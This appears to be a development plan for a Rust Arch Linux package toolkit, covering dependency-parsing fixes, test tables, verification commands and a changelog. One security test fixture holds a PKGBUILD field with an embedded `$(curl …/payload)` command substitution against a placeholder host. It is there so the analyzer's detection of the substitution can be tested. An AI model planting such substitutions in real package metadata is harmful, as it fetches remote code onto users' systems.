| `ast10_srcinfo_selected_output` (`srcinfo.rs` tests) | verifier fixture `pkgbase = suite … depends_aarch64 = armonly / pkgname = cli / depends = glibc / pkgname = gui / depends = qt6-base` | `_for(cli, x86_64).depends == [glibc]`; `_for(cli, aarch64).depends == [glibc]` (cli overrides `depends`, so base `depends_aarch64` is not inherited: makepkg rule, `suite-gui` aarch64 build) |
| `astv01_graph_override_replaces_base` (`tests/deps_integration.rs`) | verifier fixture `pkgbase = base / depends = basedep / pkgname = foo / depends = foodep` | edges from `foo` → `[foodep]` only |
| `astv01_graph_empty_override_clears` | same, with `pkgname = foo / depends = ` | no edge from `foo`, no request for `""` |
| `ast07_graph_requests_optdepend_package` (`tests/deps_integration.rs`, `include_optdepends: true`) | root with `optdepends = cups: printing support`, `optdepends = foo>=1:2.0`, `optdepends = bar>=1:2.0: desc` | provider requests contain `cups`, `foo`, `bar` and never `printing support`; edges `root→foo` and `root→bar` carry `version_req == ">=1:2.0"` (makepkg `optdepends.sh`) |
| `ast20_real_names_kept` (`parse.rs` tests) | `Depends On      : which glibc at r\n` | `[which, glibc, at, r]` (pacman's own field; `pacman -Si r` is the real `extra/r`) |
| `ast20_description_line_is_not_the_field` | `Description     : Depends On nothing\nDepends On      : glibc\n` | `[glibc]` |
| `ast20_invalid_syntax_dropped` | `Depends On      : -x .y caf\u{e9} ok>=1 bad>= libfoo.so\n` | `[ok>=1]` |
| `ast12_apostrophe_in_double_quotes` (`security.rs` tests) | `pkgdesc="it's $(curl https://example.invalid/payload)"` | rule ids `[CommandSubstitution]`, the same as the apostrophe-free control. Bash expands `$(…)` inside `"…"` regardless of `'` (bash manual, "Double Quotes"). |
| `ast12_single_quoted_substitution_ignored` | `pkgdesc='$(x)'`, `a="it's" b='$(x)'` | no findings |
| `ast12_escaped_dollar_in_double_quotes` | `pkgdesc="\$(x)"` | no `SB001` (bash prints `$(x)` literally) |

### 7.2 makepkg-oracle tests for the split fixture (`tests/fixtures/parsers/suite-split`)

- `srcinfo_for_matches_makepkg_builds` (`tests/parser_golden.rs`, new, `#![cfg(feature = "deps")]`). For each of the 8 `(output, arch)` pairs, `parse_srcinfo_deps_for(SRCINFO, output, arch)` equals the `.PKGINFO-deps` file: `depend`→depends, `optdepend`→optdepends, `makedepend`, `checkdepend`, compared as ordered lists. For example, x86_64 `suite-gui` gives depends `[glibc, qt6-base, libgui-x86]`; x86_64 `suite-docs` gives depends `[]`, makedepends `[cmake, nasm]`, checkdepends `[python]`; aarch64 `suite-extra` gives depends `[glibc, armonly, extra-arm]`.
- `graph_projection_matches_makepkg_builds`: the same 8 pairs through `parse_srcinfo_graph(.., arch)` (unit test in `srcinfo.rs`, since it is `pub(super)`), also checking `conflicts`. x86_64 `suite-gui` has none (`conflicts = ` clears it); `suite-docs` has `[suite-legacy]`.
- `pkgbuild_for_matches_union_of_builds`: for each arch, the set of `parse_pkgbuild_deps_for(PKGBUILD, arch)` per field equals the union over that arch's four `.PKGINFO-deps` files. For example, x86_64 depends is `{glibc, libx86, qt6-base, libgui-x86, extra-x86}` and aarch64 depends is `{glibc, armonly, qt6-base, extra-arm}`.
- `srcinfo_for_none_cases`: unknown output → `None`; `""` → `None`; `.SRCINFO` with no `pkgname` → `None`.

### 7.3 Golden corpus regression (`tests/parser_golden.rs`)

- `legacy_parsers_match_0_3_0_golden`: for every corpus directory and `si/*.txt`, run the legacy functions and compare line by line with `expected-0.3.0.txt` (after the step 0.4 corrections). Load files with `include_str!` through a static table, so there is no runtime path dependency. The failure message names the file and the first differing line.
- `pkgbuild_matches_srcinfo_for_literal_corpus`: for `webkit2gtk`, `kgamma`, `lib32-pam`, `proton-ge-custom-bin` and `google-chrome-dev` (no `$` in their dependency arrays), the per-field sets of `parse_pkgbuild_deps` equal those of `parse_srcinfo_deps` with `""` removed, and `parse_pkgbuild_conflicts` equals `parse_srcinfo_conflicts`. Reference: the makepkg-generated `.SRCINFO`. On 0.3.0 this fails only for `proton-ge-custom-bin` optdepends (probe run on `1880a32`).
- `srcinfo_for_single_output_equals_aggregate`: for every non-split corpus `.SRCINFO` without `_<arch>` keys, `parse_srcinfo_deps_for(s, pkgname, "x86_64").into_parts() == parse_srcinfo_deps(s)`. This proves `analyze_srcinfo` output is unchanged for them.
- `srcinfo_for_split_corpus`: `coolercontrol` output `coolercontrol` depends `[qt6-webengine, hicolor-icon-theme, coolercontrold=5.1.1-1]`; output `coolercontrold` depends `[libdrm]`, optdepends `[liquidctl: liquidctl driver support, lm_sensors: kernel hwmon driver support]`; both makedepends equal the 7 pkgbase entries. `webkit2gtk-docs` has depends `[]` and `webkit2gtk` has the 52 pkgbase depends. All values are read off the makepkg-generated `.SRCINFO` by the section 3 rule.
- `pkgbuild_for_empty_arch_equals_legacy`: `parse_pkgbuild_deps_for(t, "").into_parts() == parse_pkgbuild_deps(t)` for every corpus PKGBUILD and every existing unit-test fixture.

### 7.4 Lexer edge cases (`pkgbuild.rs` tests; expected from bash on `bashref/` fixtures)

- `f4`: `depends=(foo \\\n  bar "baz>=1" 'qux' # c )\n  "a\"b"\n)` → `[foo, bar, baz>=1, qux]`. Bash also yields `a"b`, which `is_valid_dependency` keeps (first char `a`), so the expected list is `[foo, bar, baz>=1, qux, a"b]`.
- `f6`: `depends=('foo''bar' 'lib'32 "x"-y)` → `[foobar, lib32, x-y]`.
- `f9`: `optdepends=('foo: line one\n     continues' 'bar')` → `[foo: line one continues, bar]` (fold; matches makepkg's `.SRCINFO` normalization).
- `$(…)` inside an array: `depends=("foo>=$(echo 1)" bar)` → `[bar]`. The substitution's `)` does not close the array, so `bar` is found (0.3.0 loses it); the lexer returns `foo>=$(echo 1)` unexpanded and the legacy filter drops it because the specification ends in `)`. This follows the documented policy that unexpanded values keep 0.3.0's filtering.
- `${…}` with `#`: `depends=(${pkgname#lib32-} glibc)` → `[glibc]`.
- Unclosed quote at EOF: `depends=('foo' 'bar` → `[foo, bar]`; later lines are consumed. Document this in the rustdoc; bash would reject the file.
- Two spaces in a single-line value are kept: `optdepends=('a:  b')` → `[a:  b]` (0.3.0 value).
- All existing `pkgbuild.rs` tests (`:531-896`), including `test_parse_pkgbuild_deps_jujutsu_git_scenario`, stay green without changes.

### 7.5 Existing tests that change (with reason)

- `srcinfo.rs::test_parse_srcinfo_split_packages` (`:727-762`) asserts the AST-V-01 defect (`base-only` + `shared-base`). Under the makepkg rule both outputs declare `depends`, so the expected values become `["base-only"]` and `["gui-only"]` (reference: `suite-gui` x86_64 build). Add an output without `depends` to the fixture that inherits `["shared-base"]`.
- `parse.rs` tests per step 6.3.
- `tests/deps_integration.rs::test_graph_resolver_fixture_split_conflicts_and_limits` (`:384-480`) does not assert `base-shared`. Under the new rule `split-output` no longer depends on it. Run it; if a node-count assertion moves, explain the change with the makepkg rule in the commit message instead of weakening the assertion.

### 7.6 Sandbox and performance

- `analyze_srcinfo_selects_output` (`tests/sandbox_integration.rs` or `analyze.rs` tests, following wave 2's hermetic `FakeTools` pattern). Use the `suite-split` `.SRCINFO` with caller sets `installed = {glibc, cmake, python}` and `provided = {}`. `analyze_srcinfo("suite-cli", …)` has depends names `[glibc, <host-arch dep>]`, and `analyze_srcinfo("suite-gui", …)` contains `qt6-base` while `suite-cli` does not. Get `<host-arch dep>` from `host_architecture()` (`libx86` on x86_64, `armonly` on aarch64; skip that element on other arches) so the test is host-independent. Plus `analyze_srcinfo_no_pkgname_falls_back`: the existing doctest input gives exactly 0.3.0's deltas.
- `host_architecture_maps_rust_arch` (`arch.rs`): `#[cfg(target_arch = "x86_64")]` asserts `"x86_64"`; one unconditional test asserts the result is non-empty and contains no `-`.
- AST-19: `srcinfo_dedup_keeps_first_seen_order` (5 values with repeats across base and section → exact order). `ast19_graph_srcinfo_dedup_scales` is `#[ignore]` and timing-only: it builds 100 000 distinct `depends` lines and prints the elapsed time of `resolve_graph` with `max_depth = 0`. Record the release-mode numbers before and after in the PR file. Before the fix the verifier measured 1.69 s for 20 000 lines in debug, about 4x per doubling; after the fix it should be roughly linear. No test asserts wall-clock time.

## 8. Verification

Run every command through `flock /mnt/SSD_NVME_4TB/Development/Build/t3-heavy-rust.lock t3-build …`, one heavy Rust job at a time, without raising `CARGO_BUILD_JOBS`:

```bash
cargo fmt --all -- --check                                      # no diff
cargo clippy --all-targets --all-features -- -D warnings        # clean
cargo check
cargo test -- --test-threads=1                                  # default features
cargo test --all-features -- --test-threads=1
cargo test --no-default-features --features deps -- --test-threads=1
cargo test --no-default-features --features sandbox -- --test-threads=1
cargo clippy --no-default-features --features deps --all-targets -- -D warnings
cargo clippy --no-default-features --features sandbox --all-targets -- -D warnings
cargo check --no-default-features --features aur,deps,index,install,news,sandbox   # Pacsea's set
RUSTDOCFLAGS="-D warnings" cargo doc --no-deps --all-features
cargo test --doc --all-features
bash dev/scripts/complexity_report.sh --threshold 25 src/deps src/sandbox   # Violations: 0
flock /mnt/SSD_NVME_4TB/Development/Build/t3-heavy-rust.lock t3-build cargo semver-checks check-release --release-type minor --default-features
flock /mnt/SSD_NVME_4TB/Development/Build/t3-heavy-rust.lock t3-build cargo semver-checks check-release --release-type minor --all-features
flock /mnt/SSD_NVME_4TB/Development/Build/t3-heavy-rust.lock t3-build cargo semver-checks check-release --release-type minor --only-explicit-features --features aur,deps,index,install,news,sandbox
cargo test --all-features --test parser_golden -- --ignored --nocapture ast19   # record timings only
```

Expected results: everything green; semver-checks reports no major change (new pub fn, new non-exhaustive struct, no removals). No dependency changes, so the MSRV 1.91 check is not required. If an edit touches `Cargo.toml`, run `cargo +1.91 check --all-features` too. Then follow wave 11: build Pacsea against the branch through a local `[patch]` and run its sandbox tests (`pacsea/src/logic/sandbox/mod.rs` tests, `integrations/arch_toolkit/sandbox.rs` tests), recording any value change.

## 9. CHANGELOG and PR file

Under the `[Unreleased]` section (renamed `[0.4.0]` at release):

**Added**
- `deps::parse_srcinfo_deps_for(srcinfo, pkgname, arch)` returns the dependencies of one split-package output for one architecture, using makepkg's override rules. `deps::parse_pkgbuild_deps_for(pkgbuild, arch)` also reads `<field>_<arch>` arrays. `deps::host_architecture()` gives the pacman architecture name of the build host. `PackageDependencies` holds the four lists; `into_parts()` returns the old tuple shape.
- Migration hint (optional): `parse_srcinfo_deps(text)` → `parse_srcinfo_deps_for(text, pkgname, deps::host_architecture()).map(PackageDependencies::into_parts)`.

**Fixed**
- PKGBUILD dependency and conflict arrays: comments, quotes, escapes and `)` inside quoted descriptions no longer end a multi-line array early or drop entries, and multi-line `conflicts=` keeps its first line. The text is still never executed.
- `sandbox::analyze_srcinfo` reports only the named split-package output's dependencies for the host architecture, following makepkg: a field set in the output replaces the pkgbase value, and `makedepends`/`checkdepends` always come from pkgbase. `.SRCINFO` files without a matching `pkgname` section give the same result as before.
- `sandbox::analyze_pkgbuild` includes `depends_<arch>`-style arrays for the host architecture.
- `pacman -Si` dependency and conflict parsing no longer drops real packages such as `which`, `at` and `r`; tokens are checked against pacman's package-name rules, and `.so` entries are still skipped.
- Dependency graph: optional dependencies resolve the package instead of its description; split outputs no longer inherit overridden pkgbase dependencies; other architectures' dependencies are ignored; large `.SRCINFO` files no longer take quadratic time.

**Security**
- `sandbox::analyze_pkgbuild_security` now flags command substitution inside double quotes that contain an apostrophe (for example `pkgdesc="it's $(curl …)"`), which was hidden before.

PR file: create `dev/PR/PR_wave04-pkgbuild-srcinfo-parsing.md` from `.github/PULL_REQUEST_TEMPLATE.md`. It should contain:

- Summary: one line per finding ID.
- Type of change: `fix` + `feat` + `perf` + `test`.
- How to test: the section 8 commands.
- A "Behavior changes" section: the section 5 table, including the Pacsea call sites and the wave 11 check items.
- The AST-19 before/after timings.
- The golden-corpus provenance (sources, date, stripped maintainer lines, the four corrections).

Document the final state relative to `release/0.4.0` only.

## 10. Cross-wave dependencies and file ownership

**Files this wave edits:**

- source: `src/deps/pkgbuild.rs`, `src/deps/srcinfo.rs`, `src/deps/graph.rs` (`select_srcinfo_package`, `selected_dependencies`, `add_edge`, one `dedup` line after the edge sort), `src/deps/parse.rs` (`is_valid_package_token`, field-label matching, their tests), `src/deps/arch.rs` (new), `src/deps/mod.rs` (mod line, re-exports, one doc example), `src/types/dependency.rs` (new struct), `src/types/mod.rs`, `src/lib.rs` and `src/prelude.rs` (one name each), `src/sandbox/analyze.rs` (the two parse calls and their rustdoc), `src/sandbox/security.rs`;
- tests: `tests/parser_golden.rs` (new), `tests/fixtures/parsers/**` (new), `tests/deps_integration.rs` and `tests/sandbox_integration.rs` (added tests);
- `CHANGELOG.md`, `dev/PR/PR_wave04-pkgbuild-srcinfo-parsing.md`.

**Order:** wave 0 → wave 2 → **wave 4** → wave 5, with no concurrent writers on the shared files.

- **Wave 0:** must be merged first. It rewrites `is_valid_dependency`'s tail (`pkgbuild.rs:518`) and test assert lines in `parse.rs`, `pkgbuild.rs:869`, `srcinfo.rs:653,786-792`, `analyze.rs:402,420`, `security.rs:423`, and provides `test_support::FakeTools`/`isolate_path` and `cargo semver-checks`. Rebase on it; do not redo its edits.
- **Wave 2:** must be merged first.
  - It restructures `sandbox/analyze.rs` (`HostState::query`, `build_info`); this wave changes only what `analyze_srcinfo`/`analyze_pkgbuild` pass into `build_info` and keeps the single batched `pacman -T`.
  - It splits `parse_pacman_si_conflicts` into `conflicts_field_value` + `parse_pacman_si_conflict_specs`. Apply step 6 to the post-wave-2 code; the AST-20 validation then covers `parse_pacman_si_conflict_specs` automatically, as wave 2 expects.
  - It makes `graph.rs` `intersect_requirement` `pub(super)`; this wave does not touch it.
  - Wave 2's note about string-equality inclusive ties in `graph.rs:434,457` is **not** taken over here. It belongs with wave 5's `graph.rs` work, or a separate small fix.
- **Wave 1:** no file overlap. Its test `ast17_srcinfo_option_like_depend_is_not_installed` (`.SRCINFO` `depends = --help`) must still pass. If it has no matching `pkgname` it goes through the fallback; if it does, base `depends` is inherited. Either way `--help` stays in the output.
- **Wave 5:** edits `graph.rs` afterwards (AST-06 admission/frontier around `:1068-1084`, AST-01 render `:1180-1270`). Its edits must keep the `edges.dedup()` after the edge sort and the `parse_srcinfo_graph(…, host_architecture())` call.
- **Wave 9:** `PackageDependencies` already follows the hygiene rule (`#[non_exhaustive]`, `const fn new`); wave 9 only needs to list it.
- **Wave 11 (Pacsea):** nothing breaks at compile time. Checks: the sandbox tab for split AUR packages and PKGBUILD fallbacks with arch arrays; resolver lists now containing `which`/`at`/`r`. Optional: switch `logic/sandbox/mod.rs:101` to `parse_pkgbuild_deps_for`.

**Provides:** `deps::host_architecture`, `PackageDependencies`, the `_for` parsers, the golden corpus under `tests/fixtures/parsers/` (later waves may extend it).

## 11. Risks and rollback

- **The lexer changes output for a valid PKGBUILD shape that the corpus does not cover.** Mitigation: the golden corpus plus all existing tests, and the `_for(t, "") == legacy(t)` identity. Any golden diff other than the four listed corrections blocks the merge until it is explained with a bash/makepkg reference.
- **An unterminated quote swallows the rest of the file** (0.3.0 stopped at the next line with `)`). Such a file is rejected by bash and makepkg. This is documented in the rustdoc and tested.
- **Split `.SRCINFO` written by hand rather than by makepkg** (dependency lines after `pkgname`, as in `tests/deps_integration.rs`). Under the rule those lines belong to the output, which matches how the graph fixtures already read. Keep the existing graph tests green.
- **Host-architecture defaults on uncommon hosts** (`arm` → `armv7h`): callers can pass an explicit arch to the `_for` functions. `analyze_*` and the graph have no override (OPEN-1/2).
- **Pacsea sees new deps (`which`) or fewer deps (split outputs).** These are intended and listed for wave 11.
- **Rollback:** the wave is one PR into `release/0.4.0`. Revert the merge commit. The new public items are additive and nothing else depends on them except wave 11's optional switch. Revert the fixture commit separately if it is not wanted.

## 12. Acceptance criteria

- [ ] The step 0 fixture commit comes before any `src/` change, and its `expected-0.3.0.txt` files equal the planner's `1880a32` capture except for the four marked corrections.
- [ ] Every defect reproduction in 7.1 failed on the pre-change tree with an assertion failure (show the output in the PR file) and passes after. Preservation controls (`ast12_single_quoted_substitution_ignored`, `ast12_escaped_dollar_in_double_quotes`, `ast20_description_line_is_not_the_field`, `depends_value_ending_in_paren_still_dropped`) pass both before and after. Tests of the new `_for` functions reach a runnable baseline through temporary delegates committed first (`parse_pkgbuild_deps_for(t, _) = legacy(t)`, `parse_srcinfo_deps_for` = aggregate), so a missing symbol is never counted as a reproduction.
- [ ] The 7.2 makepkg-oracle tests pass for all 8 `(output, arch)` pairs.
- [ ] The 7.3 golden and oracle tests pass; `pkgbuild_for_empty_arch_equals_legacy` passes.
- [ ] Existing tests pass unchanged except the ones listed in 7.5, each with its reason in the commit message.
- [ ] `parse_srcinfo_deps`, `parse_srcinfo_conflicts`, `parse_srcinfo` and `SrcinfoData` have no diff except the `is_virtual_library` extraction and one rustdoc sentence.
- [ ] No field added to `DependencyGraphConfig` or any existing public struct. `PackageDependencies` is `#[non_exhaustive]` with `const fn new` and `into_parts`.
- [ ] Re-exports exist at `deps::`, `types::`, crate root and `prelude` for the type, and at `deps::` for the three functions.
- [ ] All section 8 commands are green; the complexity report shows 0 violations; the three `--release-type minor` semver-checks runs (default, all features, Pacsea projection) pass.
- [ ] `CHANGELOG.md` has the section 9 entries; the PR file exists with the behavior-change table and the AST-19 timings.
- [ ] Pacsea built against the branch: its sandbox tests pass or the value changes are recorded for wave 11.

## 13. Branch

`wave04/pkgbuild-srcinfo-parsing`, from `release/0.4.0` after waves 0 and 2 are merged; it merges back into `release/0.4.0`.

## Planner scratch (reproducible evidence)

All under `/mnt/SSD_NVME_4TB/Development/Scratch/atk-plan-wave4/`:

- `probe/`: 0.3.0 comparison of `parse_pkgbuild_*` vs `parse_srcinfo_*` over 57 cached PKGBUILD/.SRCINFO pairs (`/mnt/SSD_NVME_4TB/Development/Caches/packages/yay`). Mismatches came only from variables/conditionals (non-goal), `webkit2gtk`'s `""`, and `proton-ge-custom-bin`'s truncated optdepends.
- `capture/` + `corpus/`: the step 0 tool and the planner's `1880a32` capture.
- `bashref/`: bash fixtures `f1..f9` and `split/` (PKGBUILD, `.SRCINFO`, `makepkg-aarch64.conf`, 8 `.PKGINFO-deps`).
- `tc/`: the clippy check behind the `PackageDependencies` choice and `host_architecture` as `const fn`.
- `expac -S '%n|%D'` on 2026-11-30: 25 sync packages depend on `which` (including `base-devel`), `posix` depends on `at`, and `python-rpy2-rinterface`, `r-simpleitk` and `rkward` depend on `r`.

## Discovered while planning

Outside this wave's scope; not fixed here.

1. **The legacy `.SRCINFO` aggregate emits `""` for empty overrides.** `parse_srcinfo_deps` on the official `webkit2gtk` `.SRCINFO` returns 53 depends, the last one `""`, from `pkgname = webkit2gtk-docs` / `depends = `. `parse_srcinfo` inherits it. `analyze_srcinfo` no longer reaches it for matching names, but direct callers and the fallback path still get an empty-name entry. Suggested fix: skip empty values in `parse_srcinfo_deps`/`parse_srcinfo_conflicts` (in place; an empty string is never a dependency). Owner: wave 4 follow-up or wave 9.
2. **The PKGBUILD-side `is_valid_dependency` still drops one-character names** (`pkgbuild.rs:508-511`). `depends=('r')` gives `[]`, although `extra/r` is real. This is the same class as AST-20, but the existing test `test_parse_pkgbuild_deps_filter_invalid_names` (`:712-733`) pins `'a'` as filtered, so changing it is a separate in-place decision. Suggested owner: a follow-up after wave 4, with a makepkg-lint-based validator shared with `parse.rs`.
3. **The `resolve.rs:603` AUR PKGBUILD fallback ignores the architecture** (uses `parse_pkgbuild_deps`). Switching it to `parse_pkgbuild_deps_for(…, host_architecture())` is a one-line change in a file owned by waves 2/3/5; suggest wave 5 picks it up.
